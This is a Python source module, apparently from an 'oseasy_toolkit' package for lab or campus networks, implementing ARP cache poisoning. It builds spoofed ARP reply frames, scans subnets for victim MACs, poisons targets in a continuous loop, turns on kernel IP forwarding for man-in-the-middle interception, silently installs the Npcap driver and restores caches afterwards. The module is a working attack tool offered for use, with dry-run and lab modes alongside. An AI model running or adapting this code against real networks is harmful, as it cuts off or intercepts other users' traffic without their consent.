# -*- coding: utf-8 -*-
"""ARP 二层：帧构造、网卡/网关/邻居发现、投毒与恢复、网段扫描、转发开关。

分层：这里只做「和网络打交道」的事 —— 构造字节、发帧、收帧、读系统表。
「该不该这么干、缺哪些信息」由 domain/arp_plan.py 判断；「怎么呈现」由 app/gui 与 app/cli 负责。
所以本模块不 print、不弹窗、不解析命令行。

平台差异只收在两个函数里：

* send_l2 / recv_l2 —— Linux 走 AF_PACKET（需 root），Windows 走 Npcap（wpcap.dll，需管理员）。
  上层一律传「设备名」：Linux 是网卡名（eth0），Windows 是 \\Device\\NPF_{GUID}。
* ifaces() —— Linux 读 /sys + ip + /proc；Windows 交给 platform/win/netinfo。
"""
from __future__ import annotations

import ipaddress
import os
import socket
import struct
import subprocess
import time

from oseasy_toolkit.features.discovery import arp_lab
from oseasy_toolkit.domain import arp_plan as PLAN

SYS_NET = "/sys/class/net"
#: Linux 的内核转发开关（中间人模式要打开它，否则进本机的包全被丢）
FORWARD_PATH = "/proc/sys/net/ipv4/ip_forward"
#: ARP 的 EtherType
ETH_ARP = 0x0806


class ArpError(RuntimeError):
    """二层操作失败（缺驱动 / 缺权限 / 帧发不出去）。"""


# ---------------------------------------------------------------- 帧构造
#
# 只造两种帧：ARP reply（投毒）与 ARP request（扫描）。都是 42 字节裸以太帧，
# 不含 FCS —— 网卡驱动会补。


def mac_bytes(mac):
    """AA:BB:CC:DD:EE:FF -> 6 字节；写法不合法就抛 ArpError。"""
    text = (mac or "").replace("-", ":").replace(".", "")
    raw = text.replace(":", "")
    if len(raw) != 12:
        raise ArpError("MAC 不合法：%s" % (mac,))
    try:
        return bytes.fromhex(raw)
    except ValueError:
        raise ArpError("MAC 不合法：%s" % (mac,))


def build_arp(eth_dst, eth_src, sha, spa, tha, tpa):
    """拼一个 ARP reply 帧（op=2）。参数都是 6 字节 MAC 或点分 IP 串。"""
    eth = eth_dst + eth_src + bytearray([8, 6])
    body = struct.pack("!HHBBH", 1, 0x0800, 6, 4, 2)
    body += sha + socket.inet_aton(spa) + tha + socket.inet_aton(tpa)
    return eth + body


def build_reply(victim_mac, my_mac, spoof_ip, victim_ip):
    """告诉 victim：spoof_ip 在 my_mac 上。"""
    return build_arp(mac_bytes(victim_mac), mac_bytes(my_mac),
                     mac_bytes(my_mac), spoof_ip,
                     mac_bytes(victim_mac), victim_ip)


def build_request(my_mac, my_ip, target_ip):
    """广播 ARP request（op=1）：问 target_ip 的 MAC。扫描用。"""
    eth = b"\xff" * 6 + mac_bytes(my_mac) + bytearray([8, 6])
    body = struct.pack("!HHBBH", 1, 0x0800, 6, 4, 1)
    body += mac_bytes(my_mac) + socket.inet_aton(my_ip)
    body += b"\x00" * 6 + socket.inet_aton(target_ip)
    return eth + body


def parse_arp_frames(frames):
    """从收到的裸以太帧里挑出 ARP，返回 [(发送方 IP, 发送方 MAC)]。"""
    out = []
    for frame in frames or []:
        if len(frame) < 42 or frame[12:14] != b"\x08\x06":
            continue
        if frame[14:16] != b"\x00\x01":          # hardware type = Ethernet
            continue
        if frame[16:18] != b"\x08\x00":          # protocol = IPv4
            continue
        sha = ":".join("%02X" % b for b in frame[22:28])
        spa = ".".join(str(b) for b in frame[28:32])
        out.append((spa, sha))
    return out


# ---------------------------------------------------------------- 纯解析（可在任何系统上测）
#
# 这些函数只吃文本，所以测试不需要网卡、不需要 root，也不会碰真实网络。


def _hex_ip(text):
    """/proc/net/route 里的地址是小端十六进制，转成点分十进制。"""
    try:
        raw = int(text, 16)
    except (TypeError, ValueError):
        return ""
    return ".".join(str((raw >> shift) & 0xFF) for shift in (0, 8, 16, 24))


def parse_ip_addr(text):
    """解析 `ip -4 -o addr show`，返回 [{"name","ip","prefix"}]。"""
    out = []
    for line in (text or "").splitlines():
        parts = line.split()
        if len(parts) < 4:
            continue
        name = parts[1].split("@")[0].rstrip(":")
        for index, token in enumerate(parts):
            if token != "inet" or index + 1 >= len(parts):
                continue
            addr, _sep, prefix = parts[index + 1].partition("/")
            try:
                bits = int(prefix)
            except ValueError:
                bits = 24
            out.append({"name": name, "ip": addr, "prefix": bits})
            break
    return out


def parse_route_table(text):
    """解析 /proc/net/route，返回路由行（含网关与 flags）。"""
    rows = []
    for line in (text or "").splitlines()[1:]:
        parts = line.split()
        if len(parts) < 8:
            continue
        try:
            flags = int(parts[3], 16)
        except ValueError:
            flags = 0
        rows.append({"iface": parts[0], "dest": _hex_ip(parts[1]),
                     "gateway": _hex_ip(parts[2]), "flags": flags,
                     "mask": _hex_ip(parts[7])})
    return rows


def parse_proc_net_route(text):
    """默认路由的网卡名；取不到返回空串（旧接口，界面与测试仍在用）。"""
    for row in parse_route_table(text):
        if row["dest"] == "0.0.0.0" and row["flags"] & 0x1:
            return row["iface"]
    return ""


def parse_proc_net_arp(text):
    """解析 /proc/net/arp（邻居表）。

    只保留**已完成**的条目：Flags 含 0x2（ATF_COM）且 MAC 不是全零 —— 否则会给出一个
    00:00:00:00:00:00 的「受害机 MAC」，投毒帧直接发不出去，用户还以为是工具坏了。
    """
    out = []
    for line in (text or "").splitlines()[1:]:
        parts = line.split()
        if len(parts) < 6:
            continue
        ip, _hwtype, flags, mac, _mask, iface = parts[:6]
        try:
            if not (int(flags, 16) & 0x2):
                continue
        except ValueError:
            continue
        mac = mac.upper()
        if mac in ("", "00:00:00:00:00:00"):
            continue
        out.append({"ip": ip, "mac": mac, "iface": iface})
    return out


def parse_win_arp(text):
    """解析 Windows `arp -a`（中英文都支持）。非 Windows 上也能调，纯文本处理。"""
    try:
        from oseasy_toolkit.platform.win import netinfo
    except Exception:
        return []
    return netinfo.parse_arp_a(text)


# ---------------------------------------------------------------- 网卡与网段

def _read(path):
    try:
        with open(path) as handle:
            return handle.read()
    except OSError:
        return ""


def _run(argv, timeout=8):
    """跑一条只读的查询命令；失败一律返回空串（探测性质，不该让界面崩）。"""
    try:
        proc = subprocess.run(argv, stdout=subprocess.PIPE, stderr=subprocess.DEVNULL,
                              timeout=timeout)
    except Exception:
        return ""
    return (proc.stdout or b"").decode("utf-8", "replace")


def _virtual_name(name):
    """名字一看就是虚拟/隧道网卡 —— 它们通常发不了有用的二层帧，界面上要标出来。"""
    head = (name or "").lower()
    for prefix in ("veth", "docker", "br-", "virbr", "tun", "tap", "vmnet",
                   "vboxnet", "dummy", "bond"):
        if head.startswith(prefix):
            return True
    return False


def _linux_ifaces():
    addrs = {}
    for row in parse_ip_addr(_run(["ip", "-4", "-o", "addr", "show"])):
        addrs.setdefault(row["name"], row)
    gateways = {}
    for row in parse_route_table(_read("/proc/net/route")):
        if row["dest"] == "0.0.0.0" and row["gateway"] not in ("", "0.0.0.0"):
            gateways.setdefault(row["iface"], row["gateway"])
    out = []
    try:
        names = sorted(os.listdir(SYS_NET))
    except OSError:
        return out
    for name in names:
        if name == "lo":
            continue
        mac = _read(os.path.join(SYS_NET, name, "address")).strip().upper()
        if not mac:
            continue
        state = _read(os.path.join(SYS_NET, name, "operstate")).strip()
        item = addrs.get(name) or {}
        out.append({"name": name, "mac": mac,
                    "ip": item.get("ip", "") or "",
                    "prefix": item.get("prefix", 0) or 0,
                    "gateway": gateways.get(name, ""),
                    "device": name, "up": state == "up",
                    "virtual": _virtual_name(name), "system": "linux"})
    return out


def _win_ifaces():
    try:
        from oseasy_toolkit.platform.win import netinfo
    except Exception:
        return []
    out = []
    for row in netinfo.adapters():
        out.append({"name": row.get("name") or row.get("guid") or "",
                    "mac": row.get("mac") or "",
                    "ip": row.get("ip") or "",
                    "prefix": row.get("prefix") or 0,
                    "gateway": row.get("gateway") or "",
                    "device": row.get("npf_device") or "",
                    "up": bool(row.get("up")),
                    "virtual": bool(row.get("virtual")),
                    "system": "windows"})
    return out


#: 网卡枚举的缓存有效期（秒）。
#: 为什么必须缓存：Windows 上一次枚举 = GetAdaptersAddresses + netsh，Linux 上一次 = 一个
#: 外部进程；而界面在**构造期**就会问十几次（8 个场景的 context + 自检 + 网卡下拉）。
#: 不缓存等于开机就起十几次进程，装机慢的机器上这就是「双击后要等好几秒」的主因。
IFACE_TTL = 8.0
_iface_cache = {"system": None, "rows": None, "at": 0.0}


def clear_iface_cache():
    """丢缓存：网卡状态变了要立刻看到新结果时用（对应界面「刷新网卡」）。"""
    _iface_cache["rows"] = None
    _iface_cache["at"] = 0.0


def ifaces(refresh=False, ttl=None):
    """本机网卡列表（含 MAC / IP / 前缀 / 网关 / 后端设备名）。

    device 是「发帧时该传给哪」：Linux 是网卡名，Windows 是 Npcap 设备名。
    界面显示 name，发帧用 device —— 两者不能混，混了在 Windows 上必然发不出去。

    结果按 IFACE_TTL 缓存；refresh=True 立即重查。返回的是副本，调用方改不到缓存。
    """
    now = time.monotonic()
    life = IFACE_TTL if ttl is None else ttl
    fresh = (_iface_cache["rows"] is not None
             and _iface_cache["system"] == os.name
             and now - _iface_cache["at"] <= life)
    if refresh or not fresh:
        _iface_cache["rows"] = _win_ifaces() if os.name == "nt" else _linux_ifaces()
        _iface_cache["system"] = os.name
        _iface_cache["at"] = now
    return [dict(row) for row in _iface_cache["rows"]]


def list_ifaces(refresh=False):
    """[(name, mac)]（旧接口，兼容既有调用与测试）。"""
    return [(row["name"], row["mac"]) for row in ifaces(refresh)]


def iface_names(refresh=False):
    return [row["name"] for row in ifaces(refresh)]


def find_iface(name, refresh=False):
    """按名字找网卡；name 为空时返回默认路由那块（找不到就第一块）。"""
    rows = ifaces(refresh)
    if not rows:
        return None
    for row in rows:
        if row["name"] == name:
            return row
    default = default_iface()
    for row in rows:
        if row["name"] == default:
            return row
    for row in rows:
        if row["up"] and not row["virtual"]:
            return row
    return rows[0]


def default_iface():
    """默认路由所在网卡（猜「该用哪块」的默认值）。"""
    if os.name == "nt":
        rows = _win_ifaces()
        for row in rows:
            if row["gateway"] and row["up"]:
                return row["name"]
        return rows[0]["name"] if rows else ""
    return parse_proc_net_route(_read("/proc/net/route"))


def subnet_of(name):
    """网卡所在的 CIDR（如 192.168.1.0/24）；没配 IP 返回空串。"""
    row = find_iface(name)
    if not row or not row["ip"]:
        return ""
    try:
        return str(ipaddress.ip_network("%s/%d" % (row["ip"], row["prefix"] or 24),
                                      strict=False))
    except ValueError:
        return ""


# ---------------------------------------------------------------- 邻居表

def _win_neighbors():
    """Windows 的邻居表：`arp -a` 的输出是 OEM 代码页，必须先按 cp936 试着解。"""
    try:
        proc = subprocess.run(["arp", "-a"], stdout=subprocess.PIPE,
                              stderr=subprocess.DEVNULL, timeout=10)
    except Exception:
        return []
    raw = proc.stdout or b""
    text = ""
    for enc in ("cp936", "mbcs", "utf-8", "cp1252"):
        try:
            text = raw.decode(enc)
            break
        except (LookupError, UnicodeDecodeError):
            continue
    return parse_win_arp(text)


def neighbors(iface=None):
    """当前邻居表条目；iface 非空时只保留该接口（Windows 上 iface 记的是接口 IP）。"""
    if os.name == "nt":
        rows = _win_neighbors()
    else:
        rows = parse_proc_net_arp(_read("/proc/net/arp"))
    if iface:
        rows = [row for row in rows if not row.get("iface") or row.get("iface") == iface]
    return rows


def resolve_mac(ip, iface=None, timeout=1.2, ping=True):
    """主动解析一个 IP 的 MAC：邻居表 → 主动 ARP 请求 → （可选）ping 后重查。

    为什么要这个：投毒的任何方向都必须先知道对方 MAC，而 /proc/net/arp 只有
    「最近通过信」的条目——新开的机器、静默的网关都不在里面。旧版把这件事甩给
    用户（「先 ping 一次网关」），实际上就是「功能摆在那儿但没人会用」。
    现在界面在需要时自己解析：先查表（快），再发一个 ARP 请求（准），最后才
    退化成 ping 一下再查表（应对开了 ARP 抑制/代理的交换机）。

    返回 MAC 字符串；三种手段都没结果返回空串（绝不猜一个假 MAC）。
    """
    target = (ip or "").strip()
    if not target or not PLAN.valid_ip(target):
        return ""
    hit = mac_of(target, iface)
    if hit:
        return hit
    row = find_iface(iface)
    if row is None or not row.get("mac") or not row.get("device"):
        return ""
    my_ip = row.get("ip") or "0.0.0.0"
    try:
        send_l2(row["device"], build_request(row["mac"], my_ip, target))
        frames = recv_l2(row["device"], timeout)
    except (ArpError, OSError):
        frames = []
    for spa, sha in parse_arp_frames(frames or []):
        if spa == target and sha.upper() != row["mac"].upper():
            return sha.upper()
    if not ping:
        return ""
    try:
        from oseasy_toolkit.features.scan.probe import ping as icmp_ping
        if icmp_ping(target, timeout=timeout) is None:
            return ""
    except Exception:            # noqa: BLE001 - 探活失败只是少一层兜底
        return ""
    return mac_of(target, iface)


def mac_of(ip, iface=None):
    """按 IP 在邻居表里查 MAC；查不到返回空串（绝不猜）。"""
    target = (ip or "").strip()
    if not target:
        return ""
    for row in neighbors(iface):
        if row["ip"] == target:
            return row["mac"]
    return ""


def gateway_of(iface=None):
    """网关的 IP 与 MAC（只有同网段才查得到 MAC）。"""
    row = find_iface(iface)
    ip = (row or {}).get("gateway", "")
    if not ip:
        return {"ip": "", "mac": ""}
    return {"ip": ip, "mac": mac_of(ip, iface)}


# ---------------------------------------------------------------- 后端选择
#
# Linux 有 AF_PACKET；Windows 没有，只能借系统里已装的 Npcap（wpcap.dll）。
# 两条路都收敛到 send_l2 / recv_l2，上层不用关心平台。

def _win_backend():
    """Windows 后端（导入失败说明不在 Windows 或模块不可用，返回 None）。"""
    try:
        from oseasy_toolkit.platform.win import arp_l2
    except Exception:
        return None
    return arp_l2


def backend(install_dir=None):
    """当前可用的二层后端：("linux"|"winpcap"|"none", 中文说明)。"""
    if hasattr(socket, "AF_PACKET"):
        if hasattr(os, "geteuid") and os.geteuid() != 0:
            return "none", "Linux 需要 root 才能发二层帧（sudo 后重开）"
        return "linux", "Linux AF_PACKET（root 已就绪）"
    win = _win_backend()
    if win is None:
        return "none", "既不是 Linux，也没有可用的 Windows 后端"
    ok, note = win.available(install_dir)
    return ("winpcap", note) if ok else ("none", note)


def available(install_dir=None):
    """能否发二层帧，返回 (ok, 说明)。"""
    kind, note = backend(install_dir)
    return kind != "none", note


def send_l2(device, frame, install_dir=None):
    """发一帧。device 见 ifaces() 的说明（Linux 网卡名 / Windows NPF 设备名）。"""
    if hasattr(socket, "AF_PACKET"):
        sock = socket.socket(socket.AF_PACKET, socket.SOCK_RAW)
        try:
            sock.bind((device, 0))
            sock.send(frame)
        finally:
            sock.close()
        return len(frame)
    win = _win_backend()
    if win is None:
        raise ArpError("没有可用的二层发送后端（Windows 需要 Npcap）")
    return win.send(device, frame, install_dir=install_dir)


def recv_l2(device, seconds=1.5, install_dir=None):
    """在 device 上收 seconds 秒的 ARP 帧，返回裸帧列表。

    Linux 用 AF_PACKET 绑 ETH_P_ARP（内核先过滤，用户态只收 ARP，开销小）；
    Windows 交给 Npcap 的接收循环。超时用短周期轮询，保证「停止」能及时生效。
    """
    window = max(0.2, float(seconds or 0))
    if hasattr(socket, "AF_PACKET"):
        sock = socket.socket(socket.AF_PACKET, socket.SOCK_RAW,
                             socket.htons(ETH_ARP))
        out = []
        try:
            sock.bind((device, 0))
            sock.settimeout(0.2)
            end = time.time() + window
            while time.time() < end:
                try:
                    out.append(sock.recv(2048))
                except socket.timeout:
                    continue
                except OSError:
                    break
        finally:
            sock.close()
        return out
    win = _win_backend()
    if win is None:
        raise ArpError("没有可用的二层接收后端（Windows 需要 Npcap）")
    return win.recv(device, window, install_dir=install_dir)


# ---------------------------------------------------------------- 网段扫描
#
# 为什么需要：投毒要求先知道对方 MAC，而 /proc/net/arp 只有「最近通过信」的条目。
# 以前让用户「先 ping 一下目标」——这就是典型的「加了个功能却没人会用」。
# 现在直接发 ARP 请求把整段的活机器问出来，列表里点选即可。

#: 单次扫描最多展开多少个主机地址（再多就只是慢，没有意义）
SCAN_MAX_HOSTS = 1024


def scan_scope(cidr, my_ip=""):
    """实际要扫的范围：网段过大就收窄到本机所在的 /24。

    机房/校园网常见 /16、/20，一次展开几千个地址既慢又吵，而「断网」从来只需要本网段。
    收窄后仍能覆盖同广播域的目标；跨 /24 的目标本来也不在同一广播域，投毒对它无效。
    """
    try:
        net = ipaddress.ip_network(cidr, strict=False)
    except (TypeError, ValueError):
        return cidr
    if net.num_addresses <= SCAN_MAX_HOSTS + 2:
        return cidr
    if my_ip:
        try:
            return str(ipaddress.ip_network("%s/24" % my_ip, strict=False))
        except ValueError:
            return cidr
    return cidr


def scan_cidr(cidr, iface=None, timeout=1.6, on_progress=None):
    """扫描网段，返回 [{"ip","mac"}]（已排序，排除本机）。

    失败抛 ArpError（缺后端 / 缺 root / 网卡读不到 MAC），由界面显示成人话。
    """
    from oseasy_toolkit.features.scan.networks import expand_cidr
    row = find_iface(iface)
    if row is None:
        raise ArpError("没有可用网卡（Linux 读 /sys/class/net，Windows 需要 Npcap）")
    if not row["mac"]:
        raise ArpError("网卡 %s 读不到 MAC" % row["name"])
    my_ip = row["ip"] or "0.0.0.0"
    hosts = expand_cidr(scan_scope(cidr, my_ip))
    my_mac = row["mac"]
    for index, ip in enumerate(hosts):
        if my_ip and ip == my_ip:
            continue
        send_l2(row["device"], build_request(my_mac, my_ip, ip))
        if on_progress and (index % 16 == 0):
            on_progress(index + 1, len(hosts))
    frames = recv_l2(row["device"], timeout)
    found = {}
    for spa, sha in parse_arp_frames(frames):
        if spa in hosts and sha.upper() != my_mac.upper():
            found.setdefault(spa, sha)
    for item in neighbors():          # 顺带把已有缓存补进来，免得扫描窗口错过
        ip = item.get("ip", "")
        if ip in hosts and ip != my_ip and ip not in found:
            found[ip] = item["mac"]
    if on_progress:
        on_progress(len(hosts), len(hosts))
    return [{"ip": ip, "mac": found[ip]} for ip in sorted(
        found, key=lambda text: tuple(int(part) for part in text.split(".")))]


# ---------------------------------------------------------------- 投毒 / 恢复

def frames_for(dirs, my_mac):
    """把计划里的方向变成 (方向, 帧) 列表；构造失败抛 ArpError。"""
    out = []
    for item in dirs or []:
        frame = build_reply(item["victim_mac"], my_mac, item["spoof_ip"],
                             item["victim_ip"])
        out.append((item, frame))
    return out


def dry_run(dirs, my_mac):
    """只构造不发：[(受害机 IP, 被冒充 IP, 帧十六进制)]，界面拿来给人对账。"""
    return [(item["victim_ip"], item["spoof_ip"], frame.hex())
            for item, frame in frames_for(dirs, my_mac)]


def poison(dirs, device, my_mac, interval=2.0, count=0, stop_event=None,
           on_tick=None, preview=False):
    """持续投毒：每一轮把**所有方向**各发一遍，然后等 interval 秒。

    为什么所有方向都要重发：ARP 缓存是按条目过期的，只发一个方向等于只断一半；
    而且对方随时可能用自己的 ARP 交互把条目改回去，所以必须周期性覆盖。

    count 是**帧数**上限（0 = 一直发，直到 stop_event 被置位）。
    返回实际发出的帧数；preview=True 时只返回构造好的帧，不发。
    """
    pairs = frames_for(dirs, my_mac)
    if preview:
        return pairs
    if not pairs:
        raise ArpError("没有可发送的方向")
    wait = max(0.05, float(interval or 2.0))
    sent = 0
    rounds = 0
    while True:
        for _item, frame in pairs:
            send_l2(device, frame)
            sent += 1
        rounds += 1
        if on_tick:
            on_tick(rounds, sent)
        if count and sent >= count:
            break
        if stop_event is not None:
            if stop_event.wait(wait):
                break
        else:
            time.sleep(wait)
    return sent


def restore(dirs, device, repeat=3, on_log=None):
    """按投过的方向逐条恢复：用**真实 MAC** 把正确映射发回去。

    返回 (恢复的条目数, 跳过的 spoof_ip 列表)。跳过是因为不知道真实 MAC ——
    这种情况只能等对方缓存过期，所以计划阶段就要警告，别等这里才发现。
    """
    log = on_log or (lambda text, tag="info": None)
    done = 0
    skipped = []
    for item in dirs or []:
        real = (item.get("real_mac") or "").strip()
        if not real:
            skipped.append(item.get("spoof_ip", ""))
            continue
        frame = build_reply(item["victim_mac"], real, item["spoof_ip"],
                             item["victim_ip"])
        for _ in range(max(1, int(repeat or 1))):
            send_l2(device, frame)
            time.sleep(0.05)
        done += 1
        log("恢复 %s：%s 在 %s 上" % (item["victim_ip"], item["spoof_ip"], real))
    return done, sorted(set(one for one in skipped if one))


# ---------------------------------------------------------------- 转发开关（仅 Linux）
#
# 中间人 = 双向投毒成功 + 内核把收到的包转出去。少了转发，进本机的包会被直接丢弃，
# 那就退回成「断网」了 —— 所以这两个必须绑在一起，界面上也要说清。
# Windows 侧没有等价物：IPEnableRouter 要重启才生效，而现场不允许重启，故不支持。

def forward_supported():
    """能否改内核转发，返回 (ok, 中文原因)。"""
    if os.name == "nt":
        return False, "Windows 没有 netfilter 转发（IPEnableRouter 需重启，本工具不做）"
    if not os.path.exists(FORWARD_PATH):
        return False, "内核未暴露 %s" % FORWARD_PATH
    if hasattr(os, "geteuid") and os.geteuid() != 0:
        return False, "改内核转发需要 root"
    return True, "可开转发"


def forward_get():
    """当前 ip_forward 值（读不到按 0 处理）。"""
    try:
        return int(_read(FORWARD_PATH).strip() or 0)
    except ValueError:
        return 0


def forward_set(on):
    """打开/关闭内核转发，返回 (ok, 说明)。写完会读回校验。"""
    ok, note = forward_supported()
    if not ok:
        return False, note
    want = 1 if on else 0
    try:
        with open(FORWARD_PATH, "w") as handle:
            handle.write("%d" % want)
    except OSError as exc:
        return False, "写 %s 失败：%s" % (FORWARD_PATH, exc)
    now = forward_get()
    if now != want:
        return False, "写完读回仍是 %d（权限或只读挂载？）" % now
    return True, "内核转发已%s" % ("打开" if want else "关闭")


# ---------------------------------------------------------------- 体检

def diag(install_dir=None, iface=None):
    """一次性把「能不能干、缺什么」查清楚，界面直接显示，不让用户猜。"""
    kind, note = backend(install_dir)
    row = find_iface(iface)
    gateway = gateway_of((row or {}).get("name"))
    fwd_ok, fwd_note = forward_supported()
    notes = []
    if kind == "none":
        notes.append(note)
    if row is None:
        notes.append("没有可用网卡")
    elif not row.get("ip"):
        notes.append("网卡 %s 没有 IPv4 地址：先把它配好" % row["name"])
    if not gateway["ip"]:
        notes.append("没有默认网关：断外网 / 双向 / 中间人三种场景用不了（自定 IP 仍可用）")
    elif not gateway["mac"]:
        notes.append("网关 %s 的 MAC 未知：选双向/中间人时界面会自动解析"
                     % gateway["ip"])
    if not fwd_ok and fwd_note:
        notes.append(fwd_note)
    return {"backend": {"kind": kind, "note": note, "ok": kind != "none"},
            "iface": row, "gateway": gateway, "neighbors": len(neighbors()),
            "forward": {"supported": fwd_ok, "note": fwd_note,
                        "value": forward_get()},
            "limits": list(PLAN.LIMITS), "notes": notes}


# ---------------------------------------------------------------- 安装 Npcap
#
# 界面不直接 import platform：安装器的定位与执行都经这里转发。

def installer(install_dir=None):
    """找 Npcap 安装器，返回 (路径, 说明)；找不到时路径为空串。"""
    win = _win_backend()
    if win is None:
        return "", "非 Windows，无需 Npcap"
    return win.find_installer(install_dir)


def install(install_dir=None, silent=True, timeout=300):
    """运行安装器（静默 / 提权）。返回 (ok, 说明)。

    装完请调用 backend() 复检 —— Npcap 有时返回 0 但仍需重启才可用。
    """
    win = _win_backend()
    if win is None:
        return False, "非 Windows，无需 Npcap"
    path, note = win.find_installer(install_dir)
    if not path:
        return False, note
    ok, why = win.run_installer(path, silent=silent, timeout=timeout)
    return ok, "%s；%s" % (why, note)


def portable_available():
    """本页是否支持「解包免装」（只在 Windows 且安装器里有那三个文件时）。"""
    win = _win_backend()
    if win is None:
        return False, "非 Windows"
    return True, ""


def portable_install(install_dir=None, driver_dst=None):
    """解包 + 装驱动 + 指向解包目录。返回 (ok, 说明, 命令结果)。"""
    win = _win_backend()
    if win is None:
        return False, "非 Windows，无需此步", []
    path, note = win.find_installer(install_dir)
    if not path:
        return False, note, []
    try:
        files = win.extract_payloads(path)
    except Exception as exc:
        return False, "解包失败：%s" % exc, []
    cmds = win.driver_commands(files["driver"], driver_dst=driver_dst)
    results = win.run_commands(cmds)
    ok = all(item[1] for item in results)
    if ok:
        win.set_portable_dir(files["dir"])
        msg = "已解包到 %s 并启动驱动；未重启" % files["dir"]
    else:
        bad = [(desc, out) for desc, good, out in results if not good]
        msg = "驱动安装有失败项：%s" % ("；".join("%s → %s" % (desc, out[:120])
                                           for desc, out in bad) or "未知")
    return ok, msg, results


def portable_remove():
    """撤销解包安装（停 + 删驱动服务）。"""
    win = _win_backend()
    if win is None:
        return False, "非 Windows", []
    results = win.run_commands(win.remove_commands())
    win.set_portable_dir("")
    ok = all(item[1] for item in results)
    return ok, ("已停止并删除驱动服务" if ok else "撤销有失败项，见日志"), results


def run_lab(out_path="/tmp/arp_lab.json", keep=False):
    """netns 实验入口（独立命名空间里跑 baseline → poison → restore）。"""
    return arp_lab.run(out_path=out_path, keep=keep)


__all__ = ["ArpError", "ETH_ARP", "IFACE_TTL", "backend", "available", "build_arp",
           "clear_iface_cache",
           "build_reply", "build_request", "default_iface", "diag", "dry_run",
           "find_iface", "forward_get", "forward_set", "forward_supported",
           "frames_for", "gateway_of", "iface_names", "ifaces", "install",
           "installer", "list_ifaces", "mac_bytes", "mac_of", "neighbors",
           "parse_arp_frames", "parse_ip_addr", "parse_proc_net_arp",
           "parse_proc_net_route", "parse_route_table", "parse_win_arp", "poison",
           "portable_available", "portable_install", "portable_remove", "recv_l2",
           "restore", "run_lab", "scan_cidr", "scan_scope", "send_l2", "subnet_of"]

